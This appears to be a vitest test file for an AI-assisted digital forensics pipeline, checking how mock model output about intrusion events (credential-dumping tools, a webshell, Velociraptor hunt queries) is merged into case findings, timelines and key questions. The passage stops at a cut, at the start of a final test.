import { describe, it, expect, beforeEach, vi } from "vitest";
import { mkdtemp, writeFile, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { CaseStore } from "../../src/storage/caseStore.js";
import { StateStore } from "../../src/analysis/stateStore.js";
import { MockProvider } from "../../src/providers/provider.js";
import type { AIProvider, AnalyzeRequest, AnalyzeResult } from "../../src/providers/provider.js";
import { AnalysisPipeline } from "../../src/analysis/pipeline.js";
import { emptyState } from "../../src/analysis/stateTypes.js";
import type { CaptureMetadata } from "../../src/types.js";
import { AiCostStore } from "../../src/analysis/aiCost.js";
import { AnonControlStore } from "../../src/analysis/anonControl.js";
import { lastCommittedImportBatch } from "../../src/analysis/importResume.js";
import { withEvidenceRule } from "../../src/analysis/ai/evidenceRule.js";

let caseStore: CaseStore;
let stateStore: StateStore;

function capture(seq: number): CaptureMetadata {
  return {
    caseId: "c1",
    sequenceNumber: seq,
    timestamp: `2026-05-28T10:0${seq}:00.000Z`,
    url: "https://velociraptor.local",
    tabTitle: "VR",
    triggerType: "timer",
    contentHash: "0000000000000000",
    isDuplicate: false,
    screenshotFile: `00000${seq}_t.webp`,
  };
}

const validDelta = JSON.stringify({
  findings: [
    {
      id: "f1",
      severity: "High",
      title: "PS abuse",
      description: "encoded cmd",
      relatedIocs: [],
      mitreTechniques: ["T1059"],
      status: "open",
    },
  ],
  iocs: [],
  mitreTechniques: [{ id: "T1059", name: "Command Interpreter" }],
  threadsOpened: [],
  threadsClosed: [],
  timelineNote: "reviewed processes",
  summary: "found PS abuse",
});

beforeEach(async () => {
  const root = await mkdtemp(join(tmpdir(), "dfir-pipeline-"));
  caseStore = new CaseStore(root);
  await caseStore.createCase({ caseId: "c1", name: "n", investigator: "i", aiProvider: "mock" });
  stateStore = new StateStore(caseStore);
});

describe("AnalysisPipeline", () => {
  it("analyzes a window and persists merged state", async () => {
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", validDelta),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const state = await pipeline.analyzeWindow("c1", [capture(1)]);
    expect(state.findings).toHaveLength(1);
    expect(state.findings[0].title).toBe("PS abuse");

    const reloaded = await stateStore.load("c1");
    expect(reloaded.findings).toHaveLength(1);
  });

  it("parses a delta even when the model wraps it in a ```json markdown fence", async () => {
    const fenced = "```json\n" + validDelta + "\n```";
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", fenced),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const state = await pipeline.analyzeWindow("c1", [capture(1)]);
    expect(state.findings).toHaveLength(1);
    expect(state.findings[0].title).toBe("PS abuse");
  });

  it("throws on malformed AI response and leaves state unchanged", async () => {
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", "not json at all"),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
      retries: 0,
    });

    await expect(pipeline.analyzeWindow("c1", [capture(1)])).rejects.toThrow();
    const state = await stateStore.load("c1");
    expect(state.findings).toHaveLength(0);
  });

  it("invokes onState after a successful analysis", async () => {
    let received: string | null = null;
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", validDelta),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
      onState: (s) => {
        received = s.caseId;
      },
    });
    await pipeline.analyzeWindow("c1", [capture(1)]);
    expect(received).toBe("c1");
  });

  it("a later screenshot window reusing an event id does not overwrite an earlier event (#2175)", async () => {
    const windowDelta = (description: string, severity: string, timestamp: string): string =>
      JSON.stringify({
        ...JSON.parse(validDelta),
        findings: [],
        forensicEvents: [{ id: "e1", timestamp, description, severity, mitreTechniques: [] }],
      });
    const run = (raw: string, seq: number) =>
      new AnalysisPipeline({
        provider: new MockProvider("mock", raw),
        stateStore,
        imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
      }).analyzeWindow("c1", [capture(seq)]);

    await run(windowDelta("mimikatz.exe executed on HOST-A", "Critical", "2026-05-20T10:00:00Z"), 1);
    const state = await run(windowDelta("user logon on HOST-B", "Low", "2026-05-21T09:00:00Z"), 2);

    expect(state.forensicTimeline).toHaveLength(2);
    expect(new Set(state.forensicTimeline.map((e) => e.id)).size).toBe(2);
    const first = state.forensicTimeline.find((e) => e.description.includes("mimikatz"));
    expect(first).toMatchObject({ severity: "Critical", timestamp: "2026-05-20T10:00:00Z" });
    expect(first?.sourceScreenshots).toEqual([capture(1).screenshotFile]);
  });

  it("synthesis prompt asks for granular per-technique findings (not one campaign finding)", async () => {
    const { SYNTHESIS_PROMPT } = await import("../../src/analysis/pipeline.js");
    expect(SYNTHESIS_PROMPT).toContain("SEPARATE finding for EACH distinct");
    expect(SYNTHESIS_PROMPT).toMatch(/do not collapse/i);
  });

  it("synthesis prompt tells the model to return empty findings on a genuinely clean case (#1261)", async () => {
    const { SYNTHESIS_PROMPT } = await import("../../src/analysis/pipeline.js");
    expect(SYNTHESIS_PROMPT).toMatch(/EMPTY findings array/);
    // Pin the two protective sentences too, not just the headline rule — a partial edit that keeps
    // "return an EMPTY findings array" but drops these would still suppress genuine findings on a
    // finding-rich case, which is the actual regression this instruction must never cause.
    expect(SYNTHESIS_PROMPT).toMatch(
      /a genuinely suspicious finding\s*\n?\s*stays a finding at ANY confidence/,
    );
    expect(SYNTHESIS_PROMPT).toMatch(/that is NOT the clean case/);
  });

  it("synthesis prompt prefers a partially-seen sibling directory over external logs, scoped to plausible relevance (#1218)", async () => {
    const { SYNTHESIS_PROMPT } = await import("../../src/analysis/pipeline.js");
    expect(SYNTHESIS_PROMPT).toMatch(/SIBLING subfolders you have NOT seen/);
    // Pin the narrowing guard too — without it the rule reads as "any unseen path anywhere",
    // which fires on nearly every case with a file-path finding, not just a partially-seen
    // attacker-staged tree (the actual scenario this instruction was written for).
    expect(SYNTHESIS_PROMPT).toMatch(/could plausibly answer THIS question/);
    expect(SYNTHESIS_PROMPT).toMatch(/Do not apply this to a directory with no attacker-relevant activity/);
  });

  it("synthesize derives findings + attacker path from the forensic timeline", async () => {
    // Seed a forensic timeline (as per-window extraction would build) but no findings.
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push(
      {
        id: "e1",
        timestamp: "2026-05-20T09:00:00Z",
        description: "phish opened",
        severity: "High",
        mitreTechniques: [],
        relatedFindingIds: [],
        sourceScreenshots: ["s1.webp"],
      },
      {
        id: "e2",
        timestamp: "2026-05-20T15:00:00Z",
        description: "defender disabled",
        severity: "Critical",
        mitreTechniques: [],
        relatedFindingIds: [],
        sourceScreenshots: ["s2.webp"],
      },
    );
    await stateStore.save(seeded);

    const synthDelta = JSON.stringify({
      findings: [
        {
          id: "f1",
          severity: "Critical",
          title: "Defender disabled to evade detection",
          description: "AV turned off before payload",
          relatedIocs: [],
          mitreTechniques: ["T1562.001"],
          status: "confirmed",
          relatedEventIds: ["e1", "e2"],
        },
      ],
      iocs: [],
      mitreTechniques: [{ id: "T1562.001", name: "Impair Defenses" }],
      attackerPath: "Phishing at 09:00, then Defender disabled at 15:00 to enable execution.",
      summary: "Phishing-led intrusion with defense evasion.",
      forensicEvents: [],
      threadsOpened: [],
      threadsClosed: [],
      timelineNote: "",
    });
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", synthDelta),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const state = await pipeline.synthesize("c1");
    expect(state.findings).toHaveLength(1);
    expect(state.findings[0].title).toContain("Defender disabled");
    expect(state.mitreTechniques.map((t) => t.id)).toContain("T1562.001");
    expect(state.attackerPath).toContain("Phishing");
    // synthesis must not wipe the forensic timeline it read from
    expect(state.forensicTimeline).toHaveLength(2);
  });

  it("synthesize tolerates an empty findings array on a genuinely clean case (#1261)", async () => {
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push({
      id: "e1",
      timestamp: "2026-05-20T09:00:00Z",
      description: "approved backup job wrote the scheduled archive",
      severity: "Low",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: ["s1.webp"],
    });
    await stateStore.save(seeded);

    const cleanDelta = JSON.stringify({
      findings: [],
      iocs: [],
      mitreTechniques: [],
      attackerPath: "",
      summary: "Routine, approved maintenance activity; no attacker activity identified.",
      forensicEvents: [],
      threadsOpened: [],
      threadsClosed: [],
      timelineNote: "",
    });
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", cleanDelta),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const state = await pipeline.synthesize("c1");
    expect(state.findings).toHaveLength(0);
    expect(state.lastSummary).toContain("Routine");
    // synthesis must not manufacture a placeholder finding to fill the array
    expect(state.forensicTimeline).toHaveLength(1);
  });

  it("records the synthesis call in the vision/synthesis/other cost buckets correctly", async () => {
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push({
      id: "e1",
      timestamp: "2026-05-20T09:00:00Z",
      description: "phish opened",
      severity: "High",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: ["s1.webp"],
    });
    await stateStore.save(seeded);

    const synthDelta = JSON.stringify({
      findings: [],
      iocs: [],
      mitreTechniques: [],
      attackerPath: "",
      forensicEvents: [],
      threadsOpened: [],
      threadsClosed: [],
      timelineNote: "",
      summary: "",
    });
    const aiCostStore = new AiCostStore(caseStore);
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", synthDelta, "mock-model-x"),
      stateStore,
      aiCostStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    await pipeline.synthesize("c1");

    const cost = await aiCostStore.load("c1");
    expect(cost.synthesis.totalCalls).toBe(1);
    expect(cost.synthesis.byModel["mock/mock-model-x"].calls).toBe(1);
    expect(cost.vision.totalCalls).toBe(0);
    expect(cost.other.totalCalls).toBe(0);
  });

  it("records the synthesis call in the cost buckets when anonymization is enabled (the default production path)", async () => {
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push({
      id: "e1",
      timestamp: "2026-05-20T09:00:00Z",
      description: "phish opened",
      severity: "High",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: ["s1.webp"],
    });
    await stateStore.save(seeded);

    // Explicitly seed the per-case anon control as enabled — exercises analyzeRestored's
    // SECOND branch (tokenize prompt → call provider → anon.restoreDeep), not the
    // early-return branch the sibling test above takes.
    const anonStore = new AnonControlStore(caseStore);
    await anonStore.save("c1", {
      enabled: true,
      categories: {
        IP: true,
        EMAIL: true,
        USER: true,
        HOST: true,
        DOMAIN: true,
        PATH: true,
        CMD: true,
        REG: true,
        CARD: true,
        PHONE: true,
        NATID: true,
      },
      redactSecrets: true,
      presidio: true,
    });

    const synthDelta = JSON.stringify({
      findings: [],
      iocs: [],
      mitreTechniques: [],
      attackerPath: "",
      forensicEvents: [],
      threadsOpened: [],
      threadsClosed: [],
      timelineNote: "",
      summary: "",
    });
    const aiCostStore = new AiCostStore(caseStore);
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", synthDelta, "mock-model-x"),
      stateStore,
      aiCostStore,
      anonStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    await pipeline.synthesize("c1");

    const cost = await aiCostStore.load("c1");
    expect(cost.synthesis.totalCalls).toBe(1);
    expect(cost.synthesis.byModel["mock/mock-model-x"].calls).toBe(1);
    expect(cost.vision.totalCalls).toBe(0);
    expect(cost.other.totalCalls).toBe(0);
  });

  it("skips the AI call when nothing changed since the last synthesis (and re-runs on change or force)", async () => {
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push({
      id: "e1",
      timestamp: "2026-05-20T09:00:00Z",
      description: "phish opened",
      severity: "High",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: [],
    });
    await stateStore.save(seeded);

    const synthDelta = JSON.stringify({
      findings: [],
      iocs: [],
      mitreTechniques: [],
      attackerPath: "x",
      summary: "s",
      forensicEvents: [],
      threadsOpened: [],
      threadsClosed: [],
      timelineNote: "",
    });
    const provider = new MockProvider("mock", synthDelta);
    const analyze = vi.spyOn(provider, "analyze");
    const pipeline = new AnalysisPipeline({
      provider,
      stateStore,
      imageLoader: async () => ({ base64: "A", mimeType: "image/webp" }),
    });

    await pipeline.synthesize("c1");
    expect(analyze).toHaveBeenCalledTimes(1); // first run

    await pipeline.synthesize("c1");
    expect(analyze).toHaveBeenCalledTimes(1); // unchanged inputs → skipped

    await pipeline.synthesize("c1", { force: true });
    expect(analyze).toHaveBeenCalledTimes(2); // force always runs

    // A real change to the timeline re-runs synthesis.
    const next = await stateStore.load("c1");
    next.forensicTimeline.push({
      id: "e2",
      timestamp: "2026-05-20T10:00:00Z",
      description: "new event",
      severity: "Critical",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: [],
    });
    await stateStore.save(next);
    await pipeline.synthesize("c1");
    expect(analyze).toHaveBeenCalledTimes(3);
  });

  it("suggestHunts proposes fleet-hunts from findings and pivots on the case's real indicators", async () => {
    const seeded = emptyState("c1");
    seeded.findings.push({
      id: "f1",
      severity: "Critical",
      title: "Webshell on WEB01",
      description: "ASPX webshell in web root",
      relatedIocs: ["i1"],
      mitreTechniques: ["T1505.003"],
      sourceScreenshots: [],
      firstSeen: "2026-05-20T09:00:00Z",
      lastUpdated: "2026-05-20T09:00:00Z",
      status: "open",
    });
    seeded.iocs.push({
      id: "i1",
      type: "file",
      value: "C:\\inetpub\\wwwroot\\shell.aspx",
      firstSeen: "2026-05-20T09:00:00Z",
    });
    await stateStore.save(seeded);

    let sentPrompt = "";
    const provider = {
      name: "spy",
      model: "mock-model",
      analyze: async (req: { userPrompt: string; systemPrompt: string }) => {
        sentPrompt = req.userPrompt;
        return {
          rawText: JSON.stringify({
            suggestions: [
              {
                title: "Hunt ASPX webshells fleet-wide",
                rationale: "spread check",
                vql: "SELECT FullPath FROM glob(globs='C:/inetpub/wwwroot/**/*.aspx')",
                severity: "High",
                mitreTechniques: ["T1505.003"],
                relatedFindingIds: ["f1"],
              },
              {
                title: "",
                rationale: "no title",
                vql: "SELECT 1 FROM scope()",
                severity: "Low",
                mitreTechniques: [],
                relatedFindingIds: [],
              }, // dropped by sanitizer
            ],
          }),
        };
      },
    };
    const pipeline = new AnalysisPipeline({
      provider,
      stateStore,
      imageLoader: async () => ({ base64: "A", mimeType: "image/webp" }),
    });

    const hunts = await pipeline.suggestHunts("c1");
    expect(hunts).toHaveLength(1); // the title-less one is dropped
    expect(hunts[0].vql).toContain("glob");
    expect(hunts[0].relatedFindingIds).toContain("f1");
    expect(sentPrompt).toContain("Webshell on WEB01"); // finding fed to the model
    expect(sentPrompt).toContain("shell.aspx"); // pivotable IOC fed to the model
  });

  it("suggestHunts feeds the causal evidence graph (process spawn chains) into the prompt", async () => {
    const seeded = emptyState("c1");
    seeded.findings.push({
      id: "f1",
      severity: "Critical",
      title: "Malicious macro on ALCLIENT07",
      description: "Office macro spawned PowerShell",
      relatedIocs: [],
      mitreTechniques: ["T1059.001"],
      sourceScreenshots: [],
      firstSeen: "2026-05-20T09:00:00Z",
      lastUpdated: "2026-05-20T09:00:00Z",
      status: "open",
    });
    seeded.forensicTimeline.push({
      id: "e1",
      timestamp: "2026-05-20T09:00:00Z",
      description: "winword.exe spawned powershell.exe",
      severity: "High",
      mitreTechniques: ["T1059.001"],
      relatedFindingIds: ["f1"],
      sourceScreenshots: [],
      asset: "ALCLIENT07",
      parentName: "winword.exe",
      processName: "powershell.exe",
    });
    await stateStore.save(seeded);

    let sentPrompt = "";
    const provider = {
      name: "spy",
      model: "mock-model",
      analyze: async (req: { userPrompt: string; systemPrompt: string }) => {
        sentPrompt = req.userPrompt;
        return {
          rawText: JSON.stringify({
            suggestions: [
              {
                title: "Hunt Office→PowerShell spawns fleet-wide",
                rationale: "macro execution chain",
                vql: "SELECT Name, CommandLine FROM pslist() WHERE Name =~ 'powershell'",
                severity: "High",
                mitreTechniques: ["T1059.001"],
                relatedFindingIds: ["f1"],
              },
            ],
          }),
        };
      },
    };
    const pipeline = new AnalysisPipeline({
      provider,
      stateStore,
      imageLoader: async () => ({ base64: "A", mimeType: "image/webp" }),
    });

    const hunts = await pipeline.suggestHunts("c1");
    expect(hunts).toHaveLength(1);
    expect(sentPrompt).toContain("ATTACK GRAPH"); // causal evidence graph block present
    expect(sentPrompt).toContain("winword.exe → powershell.exe"); // the spawn-chain edge fed to the model
  });

  it("suggestHunts returns [] without an AI call on an empty case", async () => {
    await stateStore.save(emptyState("c1"));
    let called = false;
    const provider = {
      name: "spy",
      model: "mock-model",
      analyze: async () => {
        called = true;
        return { rawText: "{}" };
      },
    };
    const pipeline = new AnalysisPipeline({
      provider,
      stateStore,
      imageLoader: async () => ({ base64: "A", mimeType: "image/webp" }),
    });

    const hunts = await pipeline.suggestHunts("c1");
    expect(hunts).toEqual([]);
    expect(called).toBe(false); // no findings/events → no spend
  });

  it("synthesis preserves analyst-pinned questions even when the model omits them", async () => {
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push({
      id: "e1",
      timestamp: "2026-05-20T09:00:00Z",
      description: "x",
      severity: "High",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: [],
    });
    seeded.keyQuestions.push({
      id: "aq1",
      question: "Was a USB connected?",
      status: "unknown",
      answer: "",
      pointer: "check USBSTOR",
      pinned: true,
    });
    await stateStore.save(seeded);

    // Delta whose keyQuestions do NOT include aq1 — it must survive anyway.
    const delta = JSON.stringify({
      findings: [],
      iocs: [],
      mitreTechniques: [],
      keyQuestions: [
        { id: "q1", question: "Initial access vector?", status: "unknown", answer: "", pointer: "" },
      ],
      attackerPath: "x",
      summary: "s",
      forensicEvents: [],
      threadsOpened: [],
      threadsClosed: [],
      timelineNote: "",
    });
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", delta),
      stateStore,
      imageLoader: async () => ({ base64: "A", mimeType: "image/webp" }),
    });

    const state = await pipeline.synthesize("c1", { force: true });
    const aq = state.keyQuestions.find((q) => q.id === "aq1");
    expect(aq).toBeTruthy();
    expect(aq!.pinned).toBe(true); // kept even though the model dropped it
    expect(state.keyQuestions.some((q) => q.id === "q1")).toBe(true); // model's own questions still there
  });

  it("synthesize correlates the same artifact from two sources into one event + one finding", async () => {
    const HASH = "4813e753f6f9bfa5c5de0edbb8dd3cc7f1fa51714097d3144d44e5e89dbd33ef";
    const seeded = emptyState("c1");
    // Same downloaded file reported by two tools (shared hash, same created time).
    seeded.forensicTimeline.push(
      {
        id: "m1e1",
        timestamp: "2026-05-26T08:35:23Z",
        description: `Velociraptor: downloaded evil.exe, sha256 ${HASH}`,
        severity: "High",
        mitreTechniques: [],
        relatedFindingIds: [],
        sourceScreenshots: ["0001_velo.csv"],
        sources: ["CSV import"],
      },
      {
        id: "t2e5",
        timestamp: "2026-05-26T08:35:23Z",
        description: "THOR Alert [Filescan]: Malware file found — C:\\Tools\\evil.exe",
        severity: "Critical",
        mitreTechniques: [],
        relatedFindingIds: [],
        sourceScreenshots: ["0002_thor.json"],
        sources: ["THOR"],
        sha256: HASH,
      },
    );
    await stateStore.save(seeded);

    // Model returns NO findings → the backfill creates exactly ONE (for the merged event).
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider(
        "mock",
        JSON.stringify({
          findings: [],
          iocs: [],
          mitreTechniques: [],
          attackerPath: "",
          summary: "",
          forensicEvents: [],
          threadsOpened: [],
          threadsClosed: [],
          timelineNote: "",
        }),
      ),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const state = await pipeline.synthesize("c1");
    // Two source events collapsed into one corroborated timeline event…
    expect(state.forensicTimeline).toHaveLength(1);
    expect(state.forensicTimeline[0].severity).toBe("Critical"); // most severe wins
    expect(state.forensicTimeline[0].sources).toEqual(expect.arrayContaining(["CSV import", "THOR"]));
    expect(state.forensicTimeline[0].sourceScreenshots).toEqual(
      expect.arrayContaining(["0001_velo.csv", "0002_thor.json"]),
    );
    // …and exactly ONE finding (not two) backs both tools' evidence.
    expect(state.findings).toHaveLength(1);
  });

  it("synthesize backfills a finding for a Critical event the model left uncovered", async () => {
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push({
      id: "e1",
      timestamp: "2026-05-26T12:25:36Z",
      description: "Microsoft Defender flagged Rubeus.exe (Severe)",
      severity: "Critical",
      mitreTechniques: ["T1003"],
      relatedFindingIds: [],
      sourceScreenshots: ["s1.webp"],
    });
    await stateStore.save(seeded);

    // The synthesis model returns NO findings (the failure the user reported).
    const emptyDelta = JSON.stringify({
      findings: [],
      iocs: [],
      mitreTechniques: [],
      attackerPath: "",
      summary: "",
      forensicEvents: [],
      threadsOpened: [],
      threadsClosed: [],
      timelineNote: "",
    });
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", emptyDelta),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const state = await pipeline.synthesize("c1");
    // The Critical Defender detection must not be silently lost — a finding is auto-created and linked.
    expect(state.findings).toHaveLength(1);
    expect(state.findings[0]).toMatchObject({ id: "f-auto-e1", severity: "Critical" });
    expect(state.findings[0].title).toContain("Rubeus.exe");
    expect(state.forensicTimeline[0].relatedFindingIds).toEqual(["f-auto-e1"]);
  });

  it("synthesize back-links forensic events to the correct findings via relatedEventIds", async () => {
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push(
      {
        id: "e1",
        timestamp: "2026-05-20T09:00:00Z",
        description: "SharpHound ran",
        severity: "High",
        mitreTechniques: [],
        relatedFindingIds: ["f99"],
        sourceScreenshots: [],
      }, // stale wrong guess
      {
        id: "e2",
        timestamp: "2026-05-20T15:00:00Z",
        description: "Mimikatz ran",
        severity: "Critical",
        mitreTechniques: [],
        relatedFindingIds: ["f99"],
        sourceScreenshots: [],
      },
    );
    await stateStore.save(seeded);

    const synthDelta = JSON.stringify({
      findings: [
        {
          id: "f1",
          severity: "High",
          title: "AD recon",
          description: "x",
          relatedIocs: [],
          mitreTechniques: [],
          status: "open",
          relatedEventIds: ["e1"],
        },
        {
          id: "f2",
          severity: "Critical",
          title: "Credential dumping",
          description: "y",
          relatedIocs: [],
          mitreTechniques: [],
          status: "open",
          relatedEventIds: ["e2"],
        },
      ],
      iocs: [],
      mitreTechniques: [],
      attackerPath: "p",
      summary: "s",
      forensicEvents: [],
      threadsOpened: [],
      threadsClosed: [],
      timelineNote: "",
    });
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", synthDelta),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const state = await pipeline.synthesize("c1");
    const e1 = state.forensicTimeline.find((e) => e.id === "e1")!;
    const e2 = state.forensicTimeline.find((e) => e.id === "e2")!;
    expect(e1.relatedFindingIds).toEqual(["f1"]); // corrected from stale "f99"
    expect(e2.relatedFindingIds).toEqual(["f2"]);
  });

  it("synthesize opens new threads and closes existing ones by id", async () => {
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push({
      id: "e1",
      timestamp: "2026-05-20T09:00:00Z",
      description: "phish",
      severity: "High",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: ["s1.webp"],
    });
    seeded.openThreads.push({
      id: "t0",
      description: "how did they get in?",
      status: "open",
      openedAt: "2026-05-20T08:00:00Z",
      closedAt: null,
    });
    await stateStore.save(seeded);

    const synthDelta = JSON.stringify({
      findings: [],
      iocs: [],
      mitreTechniques: [],
      attackerPath: "p",
      summary: "s",
      forensicEvents: [],
      timelineNote: "",
      threadsOpened: [{ id: "t1", description: "identify the C2 domain" }], // new lead
      threadsClosed: ["t0"], // resolved by evidence
    });
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", synthDelta),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const state = await pipeline.synthesize("c1");
    const t0 = state.openThreads.find((t) => t.id === "t0")!;
    const t1 = state.openThreads.find((t) => t.id === "t1")!;
    expect(t0.status).toBe("closed");
    expect(t0.closedAt).not.toBeNull();
    expect(t1.status).toBe("open");
    expect(t1.description).toBe("identify the C2 domain");
  });

  it("synthesize uses synthesisProvider (stronger model) when provided", async () => {
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push({
      id: "e1",
      timestamp: "2026-05-20T09:00:00Z",
      description: "phish",
      severity: "High",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: ["s1.webp"],
    });
    await stateStore.save(seeded);

    const synthDelta = JSON.stringify({
      findings: [
        {
          id: "f1",
          severity: "High",
          title: "from synth model",
          description: "d",
          relatedIocs: [],
          mitreTechniques: [],
          status: "open",
          relatedEventIds: ["e1"],
        },
      ],
      iocs: [],
      mitreTechniques: [],
      attackerPath: "p",
      summary: "s",
      forensicEvents: [],
      threadsOpened: [],
      threadsClosed: [],
      timelineNote: "",
    });
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("cheap", "EXTRACTION MODEL SHOULD NOT BE CALLED FOR SYNTHESIS"),
      synthesisProvider: new MockProvider("strong", synthDelta),
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const state = await pipeline.synthesize("c1");
    expect(state.findings).toHaveLength(1);
    expect(state.findings[0].title).toBe("from synth model");
  });

  it("synthesize excludes client-confirmed legitimate findings/IOCs even if the model returns them", async () => {
    const { FalsePositiveStore } = await import("../../src/analysis/falsePositive.js");
    const seeded = emptyState("c1");
    // Medium severity: this test is about finding/IOC legit-filtering, not the
    // high-severity backfill (which would auto-add a finding for an uncovered High event).
    seeded.forensicTimeline.push({
      id: "e1",
      timestamp: "2026-05-20T09:00:00Z",
      description: "SharpHound ran",
      severity: "Medium",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: ["s1.webp"],
    });
    await stateStore.save(seeded);

    const falsePositiveStore = new FalsePositiveStore(caseStore);
    await falsePositiveStore.save("c1", [
      {
        id: "finding:sharphound ad recon",
        kind: "finding",
        ref: "SharpHound AD recon",
        reason: "authorized-test",
        note: "authorized",
        markedAt: "",
        markedBy: "anonymous",
      },
      {
        id: "ioc:sharphound.exe",
        kind: "ioc",
        ref: "SharpHound.exe",
        reason: "authorized-test",
        note: "",
        markedAt: "",
        markedBy: "anonymous",
      },
    ]);

    // Model still (wrongly) returns the legitimate finding + IOC.
    const synthDelta = JSON.stringify({
      findings: [
        {
          id: "f1",
          severity: "High",
          title: "SharpHound AD recon",
          description: "x",
          relatedIocs: [],
          mitreTechniques: [],
          status: "open",
        },
        {
          id: "f2",
          severity: "Critical",
          title: "Mimikatz credential dumping",
          description: "y",
          relatedIocs: [],
          mitreTechniques: [],
          status: "open",
        },
      ],
      iocs: [
        { id: "i1", type: "process", value: "SharpHound.exe" },
        { id: "i2", type: "ip", value: "10.0.0.5" },
      ],
      mitreTechniques: [],
      attackerPath: "p",
      summary: "s",
      forensicEvents: [],
      threadsOpened: [],
      threadsClosed: [],
      timelineNote: "",
    });
    const pipeline = new AnalysisPipeline({
      provider: new MockProvider("mock", synthDelta),
      falsePositiveStore,
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    const state = await pipeline.synthesize("c1");
    expect(state.findings.map((f) => f.title)).toEqual(["Mimikatz credential dumping"]);
    expect(state.iocs.map((i) => i.value)).toEqual(["10.0.0.5"]);
  });

  it("synthesize asks the model to re-answer a key question whose supporting finding was just marked false-positive", async () => {
    const { FalsePositiveStore } = await import("../../src/analysis/falsePositive.js");
    const seeded = emptyState("c1");
    seeded.forensicTimeline.push({
      id: "e1",
      timestamp: "2026-05-20T09:00:00Z",
      description: "SharpHound ran",
      severity: "Medium",
      mitreTechniques: [],
      relatedFindingIds: [],
      sourceScreenshots: [],
    });
    seeded.findings.push({
      id: "f1",
      severity: "High",
      title: "SharpHound AD recon",
      description: "",
      relatedIocs: [],
      mitreTechniques: [],
      sourceScreenshots: [],
      firstSeen: "",
      lastUpdated: "",
      status: "open",
    });
    seeded.keyQuestions.push({
      id: "q_initial_access",
      question: "What was the initial access vector?",
      status: "answered",
      answer: "AD recon via SharpHound",
      pointer: "finding f1",
      relatedFindingIds: ["f1"],
    });
    await stateStore.save(seeded);

    const falsePositiveStore = new FalsePositiveStore(caseStore);
    await falsePositiveStore.save("c1", [
      {
        id: "finding:sharphound ad recon",
        kind: "finding",
        ref: "SharpHound AD recon",
        reason: "authorized-test",
        note: "authorized",
        markedAt: "",
        markedBy: "anonymous",
      },
    ]);

    let sentPrompt = "";
    const provider = {
      name: "spy",
      model: "mock-model",
      // The model complies and re-answers, but omits relatedFindingIds/keyQuestions details we don't assert on here.
      analyze: async (req: { userPrompt: string }) => {
        sentPrompt = req.userPrompt;
        return {
          rawText: JSON.stringify({
            findings: [],
            iocs: [],
            mitreTechniques: [],
            attackerPath: "",
            summary: "s",
            forensicEvents: [],
            threadsOpened: [],
            threadsClosed: [],
            timelineNote: "",
            keyQuestions: [
              {
                id: "q_initial_access",
                question: "What was the initial access vector?",
                status: "unknown",
                answer: "",
                pointer: "collect email gateway logs",
                relatedFindingIds: [],
              },
            ],
          }),
        };
      },
    };
    const pipeline = new AnalysisPipeline({
      provider,
      falsePositiveStore,
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    await pipeline.synthesize("c1");
    expect(sentPrompt).toContain("QUESTIONS TO RE-ANSWER");
    expect(sentPrompt).toContain("What was the initial access vector?");
    expect(sentPrompt).toContain("AD recon via SharpHound"); // the stale answer, shown so the model knows what to reconsider
  });

  it("synthesize resets a key question to unknown when its only supporting finding is dropped, even if the model still echoes the stale answer", async () => {
